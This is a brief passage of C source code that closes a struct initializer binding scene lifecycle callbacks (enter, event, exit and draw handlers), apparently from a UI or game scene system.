    .on_enter = scene_on_enter,
    .on_event = scene_on_event,
    .on_exit  = scene_on_exit,
    .draw     = draw,
};
